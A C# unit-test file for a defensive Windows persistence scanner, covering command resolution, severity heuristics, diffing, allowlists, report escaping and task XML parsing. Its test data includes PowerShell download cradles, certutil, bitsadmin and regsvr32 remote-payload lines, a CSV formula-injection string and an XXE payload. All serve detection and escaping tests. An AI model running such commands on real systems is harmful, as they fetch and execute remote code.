using Crypton.PersistenceScanner.Core;

namespace Crypton.PersistenceScanner.Tests;

public class ResolverTests
{
    private static readonly HashSet<string> Files = new(StringComparer.OrdinalIgnoreCase)
    {
        @"C:\Windows\System32\rundll32.exe", @"C:\Windows\System32\regsvr32.exe", @"C:\Windows\System32\cmd.exe",
        @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", @"C:\Windows\System32\wscript.exe",
        @"C:\Windows\System32\mshta.exe", @"C:\Windows\System32\svchost.exe", @"C:\Windows\System32\msv1_0.dll",
        @"C:\Program Files\My App\app.exe", @"C:\Windows\System32\drivers\x.sys",
        @"C:\Windows\System32\autochk.exe",
    };

    private static CommandLineResolver R() => new(Files.Contains, @"C:\Windows", null,
        s => s.Replace("%SystemRoot%", @"C:\Windows", StringComparison.OrdinalIgnoreCase).Replace("%APPDATA%", @"C:\Users\u\AppData\Roaming"));

    [Theory]
    [InlineData("\"C:\\Program Files\\My App\\app.exe\" -silent", @"C:\Program Files\My App\app.exe", "-silent")]
    [InlineData("C:\\Program Files\\My App\\app.exe -silent", @"C:\Program Files\My App\app.exe", "-silent")]
    [InlineData("%SystemRoot%\\System32\\svchost.exe -k netsvcs", @"C:\Windows\System32\svchost.exe", "-k netsvcs")]
    [InlineData("svchost -k x", @"C:\Windows\System32\svchost.exe", "-k x")]
    public void Resolves_quotes_spaces_env(string cmd, string path, string args)
    {
        var r = R().Resolve(cmd);
        Assert.Equal(path, r.Path);
        Assert.Equal(args, r.Arguments);
        Assert.Null(r.Wrapper);
    }

    [Fact]
    public void Unquoted_missing_path_with_spaces_picks_exe_prefix()
    {
        var r = R().Resolve(@"C:\Program Files (x86)\Gone\gone.exe /min");
        Assert.Equal(@"C:\Program Files (x86)\Gone\gone.exe", r.Path);
    }

    [Theory]
    [InlineData(@"\SystemRoot\System32\drivers\x.sys", @"C:\Windows\System32\drivers\x.sys")]
    [InlineData(@"System32\drivers\x.sys", @"C:\Windows\System32\drivers\x.sys")]
    [InlineData(@"\??\C:\Windows\System32\drivers\x.sys", @"C:\Windows\System32\drivers\x.sys")]
    [InlineData("autocheck autochk *", @"C:\Windows\System32\autochk.exe")]
    public void Resolves_driver_prefixes(string cmd, string path) => Assert.Equal(path, R().Resolve(cmd).Path);

    [Theory]
    [InlineData(@"rundll32.exe C:\Users\u\AppData\Local\evil.dll,Start", @"C:\Users\u\AppData\Local\evil.dll")]
    [InlineData("rundll32 \"C:\\p q\\a.dll\",Entry arg", @"C:\p q\a.dll")]
    [InlineData(@"rundll32.exe /d acproxy.dll,PerformAutochkOperations", "acproxy.dll")]
    [InlineData(@"regsvr32 /s /n /i:x C:\Temp\x.dll", @"C:\Temp\x.dll")]
    [InlineData(@"cmd.exe /c C:\Temp\run.bat", @"C:\Temp\run.bat")]
    [InlineData("cmd /c start \"\" \"C:\\Program Files\\My App\\app.exe\"", @"C:\Program Files\My App\app.exe")]
    [InlineData("powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"%APPDATA%\\s.ps1\"", @"C:\Users\u\AppData\Roaming\s.ps1")]
    [InlineData(@"wscript.exe //B C:\Users\Public\a.vbs", @"C:\Users\Public\a.vbs")]
    [InlineData(@"mshta C:\Temp\x.hta", @"C:\Temp\x.hta")]
    public void Wrappers_show_target(string cmd, string target)
    {
        var r = R().Resolve(cmd);
        Assert.Equal(target, r.Path);
        Assert.NotNull(r.Wrapper);
    }

    [Theory]
    [InlineData("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \"")]
    [InlineData("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll")]
    [InlineData("mshta http://example.invalid/a.hta")]
    [InlineData("powershell -enc AAAA")]
    public void Script_or_url_wrappers_keep_the_lolbin_as_path(string cmd)
    {
        var r = R().Resolve(cmd);
        Assert.NotNull(r.Path);
        Assert.StartsWith(@"C:\Windows\System32\", r.Path);
    }

    [Fact]
    public void Default_extension_for_lsa_names() => Assert.Equal(@"C:\Windows\System32\msv1_0.dll", R().Resolve("msv1_0", ".dll").Path);

    [Fact]
    public void Empty_and_switch_only_commands_have_no_path()
    {
        Assert.Null(R().Resolve("").Path);
        Assert.Null(R().Resolve("/UserInstall").Path);
    }

    [Fact]
    public void Tokenize_respects_quotes() =>
        Assert.Equal(new[] { "-File", @"C:\a b\c.ps1", "-x" }, CommandLineResolver.Tokenize("-File \"C:\\a b\\c.ps1\" -x"));
}

public class HeuristicTests
{
    private static PersistenceEntry E(string cmd, string? path = null, SignatureStatus sig = SignatureStatus.Valid, bool exists = true, string cat = Categories.Registry) => new()
    {
        Category = cat, Location = "HKCU\\Run", Name = "n", Command = cmd, ImagePath = path ?? @"C:\Windows\System32\x.exe",
        Exists = exists, Signature = sig, Signer = "Microsoft Windows",
    };

    [Theory]
    [InlineData("powershell.exe -nop -w hidden -enc SQBFAFgA")]
    [InlineData("powershell -EncodedCommand AAAA")]
    [InlineData("pwsh -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"")]
    [InlineData("mshta javascript:alert(1)")]
    [InlineData("mshta http://example.invalid/x.hta")]
    [InlineData("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"")]
    [InlineData("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll")]
    [InlineData("certutil -urlcache -split -f http://x/a.exe a.exe")]
    [InlineData("bitsadmin /transfer j http://x/a.exe C:\\a.exe")]
    [InlineData("cmd /c powershell -nop -c whoami")]
    public void Lolbin_script_args_are_high(string cmd)
    {
        var e = E(cmd);
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.High, e.Severity);
        Assert.True(e.HasLolbin);
    }

    [Theory]
    [InlineData("wscript.exe C:\\x\\a.vbs")]
    [InlineData("cscript //nologo a.js")]
    public void Script_host_is_medium(string cmd)
    {
        var e = E(cmd);
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.Medium, e.Severity);
    }

    [Fact]
    public void Plain_signed_system_entry_is_info()
    {
        var e = E(@"C:\Windows\System32\x.exe /a");
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.Info, e.Severity);
        Assert.Empty(e.Findings);
    }

    [Fact]
    public void Unsigned_in_appdata_is_high()
    {
        var e = E(@"C:\Users\u\AppData\Roaming\upd\updater.exe", @"C:\Users\u\AppData\Roaming\upd\updater.exe", SignatureStatus.Unsigned);
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.High, e.Severity);
        Assert.Contains(e.Findings, f => f.Text.Contains("yazabildiği"));
    }

    [Fact]
    public void Unsigned_in_program_files_is_low()
    {
        var e = E(@"C:\Program Files\A\a.exe", @"C:\Program Files\A\a.exe", SignatureStatus.Unsigned);
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.Low, e.Severity);
    }

    [Fact]
    public void Missing_file_is_medium()
    {
        var e = E(@"C:\Gone\a.exe", @"C:\Gone\a.exe", SignatureStatus.NotChecked, exists: false);
        Heuristics.Evaluate(e);
        Assert.Equal(Severity.Medium, e.Severity);
        Assert.Contains(e.Findings, f => f.Text.Contains("bulunamadı"));
    }

    [Fact]
    public void Hidden_task_and_wmi_and_recent_are_flagged()
    {
        var t = E("x", cat: Categories.Task);
        t.Hidden = true;
        Heuristics.Evaluate(t);
        Assert.Contains(t.Findings, f => f.Text.Contains("Gizli"));

        var w = E("select * from x", cat: Categories.Wmi);
        w.Details = "ActiveScriptEventConsumer";
        Heuristics.Evaluate(w);
        Assert.Equal(Severity.High, w.Severity);

        var r = E(@"C:\Program Files\A\a.exe", @"C:\Program Files\A\a.exe");
        r.Created = new DateTime(2026, 12, 10);
        Heuristics.Evaluate(r, new HeuristicOptions { RecentDays = 7, Now = new DateTime(2026, 12, 12) });
        Assert.Contains(r.Findings, f => f.Text.Contains("7 gün"));
        Heuristics.Evaluate(r, new HeuristicOptions { RecentDays = 1, Now = new DateTime(2026, 12, 12) });
        Assert.DoesNotContain(r.Findings, f => f.Text.Contains("gün içinde oluşturulmuş"));
    }

    [Theory]
    [InlineData(@"C:\Users\u\AppData\Local\Temp\a.exe", true)]
    [InlineData(@"C:\Users\Public\a.exe", true)]
    [InlineData(@"C:\ProgramData\a.exe", true)]
    [InlineData(@"C:\ProgramData\Vendor\a.exe", false)]
    [InlineData(@"C:\Users\u\Downloads\a.exe", true)]
    [InlineData(@"C:\Program Files\a.exe", false)]
    [InlineData(@"C:\Windows\System32\a.exe", false)]
    public void User_writable_paths(string p, bool expected) => Assert.Equal(expected, Heuristics.IsUserWritablePath(p));

    [Theory]
    [InlineData(@"C:\x\xkqzvbtrwp.exe", true)]
    [InlineData(@"C:\x\a8f3c91d2e7b.exe", true)]
    [InlineData(@"C:\x\k3j9x8q2m7z1.exe", true)]
    [InlineData(@"C:\x\OneDrive.exe", false)]
    [InlineData(@"C:\x\SecurityHealthSystray.exe", false)]
    [InlineData(@"C:\x\svchost.exe", false)]
    public void Random_names(string p, bool expected) => Assert.Equal(expected, Heuristics.LooksRandom(p));
}

public class DiffAndAllowlistTests
{
    private static PersistenceEntry E(string name, string cmd, string? sha = "AA", string cat = Categories.Registry) => new()
    {
        Category = cat, Location = @"HKCU\Run", Name = name, Command = cmd, ImagePath = cmd, Sha256 = sha,
    };

    [Fact]
    public void Diff_detects_new_removed_changed_and_same()
    {
        var baseline = new[] { E("a", @"C:\a.exe"), E("b", @"C:\b.exe"), E("c", @"C:\c.exe"), E("d", @"C:\d.exe") };
        var current = new[]
        {
            E("a", @"C:\A.EXE"),                  // aynı (büyük/küçük harf normalize)
            E("b", @"C:\b.exe", sha: "BB"),       // hash değişti
            E("c", @"C:\c2.exe"),                 // komut değişti
            E("e", @"C:\e.exe"),                  // yeni
        };
        var d = DiffEngine.Compare(baseline, current);
        Assert.Equal(DiffKind.Same, d.Single(x => x.Entry.Name == "a").Kind);
        Assert.Equal(DiffKind.Changed, d.Single(x => x.Entry.Name == "b").Kind);
        Assert.Contains("SHA-256", d.Single(x => x.Entry.Name == "b").ChangeNote);
        Assert.Equal(DiffKind.Changed, d.Single(x => x.Entry.Name == "c").Kind);
        Assert.Equal(DiffKind.New, d.Single(x => x.Entry.Name == "e").Kind);
        Assert.Equal(DiffKind.Removed, d.Single(x => x.Entry.Name == "d").Kind);
        Assert.Equal(5, d.Count);
    }

    [Fact]
    public void Diff_handles_duplicates_as_multiset()
    {
        var b = new[] { E("x", "C:\\x.exe") };
        var c = new[] { E("x", "C:\\x.exe"), E("x", "C:\\x.exe") };
        var d = DiffEngine.Compare(b, c);
        Assert.Single(d, x => x.Kind == DiffKind.Same);
        Assert.Single(d, x => x.Kind == DiffKind.Changed || x.Kind == DiffKind.New);
    }

    [Fact]
    public void Key_includes_category_location_name_and_normalized_command()
    {
        Assert.Equal(E("n", "  \"C:\\A  B.exe\" ").DiffKey, E("N", "c:\\a b.exe").DiffKey);
        Assert.NotEqual(E("n", "x", cat: Categories.Task).DiffKey, E("n", "x").DiffKey);
    }

    [Fact]
    public void Allowlist_matching()
    {
        var e = E("n", @"C:\Program Files\Vendor\a.exe", sha: "ABC");
        e.Signature = SignatureStatus.Valid;
        e.Signer = "Vendor Ltd";
        Assert.True(Allowlist.Matches(new AllowRule { Type = AllowRuleType.Signer, Value = "vendor ltd" }, e));
        Assert.True(Allowlist.Matches(new AllowRule { Type = AllowRuleType.PathPrefix, Value = @"C:\Program Files\Vendor" }, e));
        Assert.True(Allowlist.Matches(new AllowRule { Type = AllowRuleType.PathPrefix, Value = @"C:\Program Files\" }, e));
        Assert.False(Allowlist.Matches(new AllowRule { Type = AllowRuleType.PathPrefix, Value = @"C:\Program Files\Ven" }, e));
        Assert.True(Allowlist.Matches(new AllowRule { Type = AllowRuleType.Hash, Value = "abc" }, e));
        e.Signature = SignatureStatus.Unsigned;
        Assert.False(Allowlist.Matches(new AllowRule { Type = AllowRuleType.Signer, Value = "Vendor Ltd" }, e));
    }

    [Fact]
    public void Microsoft_toggle_and_lolbin_are_never_hidden()
    {
        var a = new Allowlist { HideMicrosoftSigned = true };
        var ms = E("n", @"C:\Windows\System32\x.exe");
        ms.Signature = SignatureStatus.ValidCatalog;
        ms.Signer = "Microsoft Windows";
        Heuristics.Evaluate(ms);
        Assert.True(a.Hides(ms));

        var lol = E("p", "powershell -enc AAAA");
        lol.ImagePath = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        lol.Exists = true;
        lol.Signature = SignatureStatus.ValidCatalog;
        lol.Signer = "Microsoft Windows";
        Heuristics.Evaluate(lol);
        Assert.False(a.Hides(lol));
        a.Rules.Add(new AllowRule { Type = AllowRuleType.Signer, Value = "Microsoft Windows" });
        Assert.False(a.Hides(lol));

        a.HideMicrosoftSigned = false;
        a.Rules.Clear();
        Assert.False(a.Hides(ms));
    }

    [Fact]
    public void BuildRows_only_diffs_and_allowlist()
    {
        var b = new ScanResult { Entries = { E("a", "C:\\a.exe") } };
        var s = new ScanResult { Entries = { E("a", "C:\\a.exe"), E("z", "C:\\z.exe", sha: "ZZ") } };
        Assert.Single(Scanner.BuildRows(s, b, true, null));
        Assert.Equal(2, Scanner.BuildRows(s, b, false, null).Count);
        Assert.Equal(2, Scanner.BuildRows(s, null, true, null).Count);
        var allow = new Allowlist { HideMicrosoftSigned = false, Rules = { new AllowRule { Type = AllowRuleType.Hash, Value = "ZZ" } } };
        Assert.Empty(Scanner.BuildRows(s, b, true, allow));
    }
}

public class ReportTests
{
    [Theory]
    [InlineData("=cmd|' /C calc'!A0", "\"'=cmd|' /C calc'!A0\"")]
    [InlineData("+1", "\"'+1\"")]
    [InlineData("-2", "\"'-2\"")]
    [InlineData("@SUM(1)", "\"'@SUM(1)\"")]
    [InlineData("\tx", "\"'\tx\"")]
    [InlineData("a\"b", "\"a\"\"b\"")]
    [InlineData("normal", "\"normal\"")]
    [InlineData(null, "\"\"")]
    public void Csv_is_formula_safe(string? input, string expected) => Assert.Equal(expected, Reports.CsvCell(input));

    private static ReportData Data() => new()
    {
        Scan = new ScanResult { Machine = "PC", User = "u", TakenAt = new DateTime(2026, 12, 12) },
        Items =
        {
            new DiffItem
            {
                Kind = DiffKind.New,
                Entry = new PersistenceEntry { Category = Categories.Registry, Name = "<script>x</script>", Command = "=evil|x", Severity = Severity.High },
            },
        },
    };

    [Fact]
    public void Html_is_encoded_and_markdown_escapes_pipes()
    {
        var html = Reports.ToHtml(Data());
        Assert.DoesNotContain("<script>x", html);
        Assert.Contains("&lt;script&gt;", html);
        var md = Reports.ToMarkdown(Data());
        Assert.Contains("\\|", md);
        Assert.Contains("Yüksek", md);
        var csv = Reports.ToCsv(Data());
        Assert.Contains("\"'=evil|x\"", csv);
    }

    [Fact]
    public void Write_by_extension_and_rejects_unknown()
    {
        var dir = Path.Combine(Path.GetTempPath(), "cps-" + Guid.NewGuid().ToString("N"));
        try
        {
            foreach (var ext in new[] { ".md", ".html", ".csv", ".json" })
            {
                var p = Path.Combine(dir, "r" + ext);
                Reports.Write(Data(), p);
                Assert.True(new FileInfo(p).Length > 50);
            }
            Assert.Throws<ArgumentException>(() => Reports.Write(Data(), Path.Combine(dir, "r.txt")));
        }
        finally { if (Directory.Exists(dir)) Directory.Delete(dir, true); }
    }
}

public class TaskXmlTests
{
    private const string Sample = """
        <?xml version="1.0" encoding="UTF-16"?>
        <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
          <RegistrationInfo><Date>2026-12-01T10:00:00</Date><Author>CORP\admin</Author></RegistrationInfo>
          <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger><CalendarTrigger/></Triggers>
          <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
          <Settings><Hidden>true</Hidden><Enabled>false</Enabled></Settings>
          <Actions Context="Author">
            <Exec><Command>C:\Users\Public\a.exe</Command><Arguments>-q "x y"</Arguments></Exec>
            <ComHandler><ClassId>{11111111-2222-3333-4444-555555555555}</ClassId></ComHandler>
          </Actions>
        </Task>
        """;

    [Fact]
    public void Parses_actions_triggers_flags()
    {
        var t = TaskXmlParser.Parse(Sample, @"\Folder\T1");
        Assert.Equal(@"CORP\admin", t.Author);
        Assert.True(t.Hidden);
        Assert.False(t.Enabled);
        Assert.Equal("S-1-5-18", t.RunAs);
        Assert.Equal("HighestAvailable", t.RunLevel);
        Assert.Equal(new[] { "LogonTrigger", "CalendarTrigger" }, t.Triggers);
        Assert.Equal(2, t.Actions.Count);
        Assert.Equal(@"C:\Users\Public\a.exe", t.Actions[0].Command);
        Assert.Equal("-q \"x y\"", t.Actions[0].Arguments);
        Assert.Equal("ComHandler", t.Actions[1].Kind);
        Assert.Equal(new DateTime(2026, 12, 1, 10, 0, 0), t.Date);
    }

    [Fact]
    public void Defaults_when_settings_missing()
    {
        var t = TaskXmlParser.Parse("<Task><Actions><Exec><Command>x.exe</Command></Exec></Actions></Task>", @"\T");
        Assert.False(t.Hidden);
        Assert.True(t.Enabled);
        Assert.Single(t.Actions);
    }

    [Fact]
    public void Dtd_is_rejected()
    {
        const string xxe = """<?xml version="1.0"?><!DOCTYPE Task [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]><Task><RegistrationInfo><Author>&x;</Author></RegistrationInfo></Task>""";
        Assert.ThrowsAny<System.Xml.XmlException>(() => TaskXmlParser.Parse(xxe, @"\T"));
    }
}

public class CliTests
{
    [Fact]
    public void Parses_full_command_line()
    {
        var o = Cli.Parse(new[] { "--scan", "--baseline", "b.json", "--report", "r.md", "--report", "r.csv", "--save-baseline", "n.json", "--recent-days", "30", "--all" }, out var err);
        Assert.Null(err);
        Assert.NotNull(o);
        Assert.True(o!.Scan);
        Assert.Equal("b.json", o.Baseline);
        Assert.Equal(new[] { "r.md", "r.csv" }, o.Reports);
        Assert.Equal("n.json", o.SaveBaseline);
        Assert.Equal(30, o.RecentDays);
        Assert.True(o.All);
    }

    [Theory]
    [InlineData("--baseline")]
    [InlineData("--report", "x.txt")]
    [InlineData("--recent-days", "abc")]
    [InlineData("--bogus")]
    [InlineData("--report", "--scan")]
    public void Rejects_bad_arguments(params string[] args)
    {
        Assert.Null(Cli.Parse(args, out var err));
        Assert.False(string.IsNullOrEmpty(err));
    }

    [Fact]
    public void Report_implies_scan_and_help_prints_usage()
    {
        Assert.True(Cli.Parse(new[] { "--report", "a.html" }, out _)!.Scan);
        var sw = new StringWriter();
        Assert.Equal(Cli.ExitOk, Cli.Run(Cli.Parse(new[] { "--help" }, out _)!, sw));
        Assert.Contains("--baseline", sw.ToString());
    }
}
